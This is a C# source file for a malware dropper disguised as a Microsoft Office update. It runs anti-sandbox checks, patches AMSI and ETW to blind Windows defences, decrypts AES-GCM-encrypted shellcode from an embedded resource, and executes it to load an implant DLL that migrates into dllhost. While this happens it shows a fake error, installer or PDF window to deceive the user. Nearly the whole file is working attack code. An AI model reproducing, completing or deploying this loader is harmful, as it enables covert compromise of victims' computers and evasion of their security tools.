using System;
using System.IO;
using System.Reflection;
using System.Security.Cryptography;
using System.Threading;

namespace Microsoft.Office.Update
{
    static class Program
    {
        // Placeholder marker — the builder patches the payload after this sequence
        private static readonly byte[] MARKER = new byte[] {
            0xDE, 0xDE, 0xDE, 0xDE, 0xDE, 0xDE, 0xDE, 0xDE,
            0xDE, 0xDE, 0xDE, 0xDE, 0xDE, 0xDE, 0xDE, 0xDE,
            0xDE, 0xDE, 0xDE, 0xDE, 0xDE, 0xDE, 0xDE, 0xDE,
            0xDE, 0xDE, 0xDE, 0xDE, 0xDE, 0xDE, 0xDE, 0xDE
        };

        [STAThread]
        static void Main()
        {
            // Anti-sandbox: delay before any suspicious operations
            Thread.Sleep(3500);

            // Environment checks
            if (Environment.ProcessorCount < 2) return;
            if (!CheckMemory()) return;
            if (!CheckUserArtifacts()) return;

            // Patch AMSI before anything else
            NativeApi.PatchAmsi();
            NativeApi.PatchEtw();

            // Load payload from embedded resource
            byte[] resourceData = LoadEmbeddedPayload();
            if (resourceData == null) return;

            // Find the marker and parse the payload
            int markerPos = FindMarker(resourceData);
            if (markerPos < 0) return;

            int offset = markerPos + 32; // skip marker

            // Read AES key (32 bytes)
            byte[] aesKey = new byte[32];
            Buffer.BlockCopy(resourceData, offset, aesKey, 0, 32);
            offset += 32;

            // Read AES nonce (12 bytes)
            byte[] aesNonce = new byte[12];
            Buffer.BlockCopy(resourceData, offset, aesNonce, 0, 12);
            offset += 12;

            // Read shellcode length (4 bytes LE)
            int scLen = BitConverter.ToInt32(resourceData, offset);
            offset += 4;

            // Read encrypted shellcode
            byte[] encryptedSc = new byte[scLen];
            Buffer.BlockCopy(resourceData, offset, encryptedSc, 0, scLen);
            offset += scLen;

            // Read decoy type (1 byte)
            byte decoyType = resourceData[offset];
            offset += 1;

            // Read decoy data length
            int decoyLen = BitConverter.ToInt32(resourceData, offset);
            offset += 4;

            // Read decoy data
            byte[] decoyData = null;
            if (decoyLen > 0)
            {
                decoyData = new byte[decoyLen];
                Buffer.BlockCopy(resourceData, offset, decoyData, 0, decoyLen);
            }

            // Decrypt shellcode using AES-256-GCM
            byte[] shellcode = DecryptPayload(encryptedSc, aesKey, aesNonce);

            // Zero the key material
            Array.Clear(aesKey, 0, aesKey.Length);
            Array.Clear(aesNonce, 0, aesNonce.Length);
            Array.Clear(encryptedSc, 0, encryptedSc.Length);

            if (shellcode == null) return;

            // Execute shellcode in a new thread
            Thread scThread = new Thread(() => NativeApi.ExecuteShellcode(shellcode));
            scThread.IsBackground = true;
            scThread.Start();

            // Zero the managed copy
            Array.Clear(shellcode, 0, shellcode.Length);

            // Show decoy UI on main thread
            ShowDecoy(decoyType, decoyData);

            // Keep process alive for the shellcode thread
            // The shellcode (sRDI) loads the implant DLL which spawns dllhost
            // After migration completes, we can exit
            Thread.Sleep(30000);
        }

        static byte[] LoadEmbeddedPayload()
        {
            var assembly = Assembly.GetExecutingAssembly();
            foreach (string name in assembly.GetManifestResourceNames())
            {
                if (name.EndsWith("payload.bin", StringComparison.OrdinalIgnoreCase))
                {
                    using (var stream = assembly.GetManifestResourceStream(name))
                    {
                        if (stream == null) continue;
                        byte[] data = new byte[stream.Length];
                        stream.Read(data, 0, data.Length);
                        return data;
                    }
                }
            }
            return null;
        }

        static int FindMarker(byte[] data)
        {
            for (int i = 0; i <= data.Length - MARKER.Length; i++)
            {
                bool found = true;
                for (int j = 0; j < MARKER.Length; j++)
                {
                    if (data[i + j] != MARKER[j]) { found = false; break; }
                }
                if (found) return i;
            }
            return -1;
        }

        static byte[] DecryptPayload(byte[] encrypted, byte[] key, byte[] nonce)
        {
            // AES-256-GCM: last 16 bytes are the auth tag
            if (encrypted.Length < 16) return null;

            int cipherLen = encrypted.Length - 16;
            byte[] ciphertext = new byte[cipherLen];
            byte[] tag = new byte[16];
            Buffer.BlockCopy(encrypted, 0, ciphertext, 0, cipherLen);
            Buffer.BlockCopy(encrypted, cipherLen, tag, 0, 16);

            using (var aes = new AesGcm(key))
            {
                byte[] plaintext = new byte[cipherLen];
                aes.Decrypt(nonce, ciphertext, tag, plaintext);
                return plaintext;
            }
        }

        static bool CheckMemory()
        {
            try
            {
                // Check total physical memory > 2 GB
                var ci = new global::System.Diagnostics.PerformanceCounter(
                    "Memory", "Available MBytes");
                // If we can even create a perf counter, we're probably not in
                // a minimal sandbox. The actual check: total installed > 2 GB.
                // Use WMI-free approach via GlobalMemoryStatusEx
                return NativeApi.GetPhysicalMemoryMB() > 2048;
            }
            catch { return true; } // fail open
        }

        static bool CheckUserArtifacts()
        {
            // Check for recent user activity (documents, desktop shortcuts)
            string desktop = Environment.GetFolderPath(Environment.SpecialFolder.Desktop);
            string docs = Environment.GetFolderPath(Environment.SpecialFolder.MyDocuments);
            try
            {
                int desktopItems = Directory.GetFileSystemEntries(desktop).Length;
                int docItems = Directory.GetFileSystemEntries(docs).Length;
                return desktopItems > 2 || docItems > 2;
            }
            catch { return true; }
        }

        static void ShowDecoy(byte decoyType, byte[] decoyData)
        {
            switch (decoyType)
            {
                case 1: // Error
                    Decoys.ErrorDecoy.Show(decoyData);
                    break;
                case 2: // Installer
                    Decoys.InstallerDecoy.Show();
                    break;
                case 3: // PDF
                    Decoys.PdfDecoy.Show(decoyData);
                    break;
                default: // None — silent
                    break;
            }
        }
    }
}
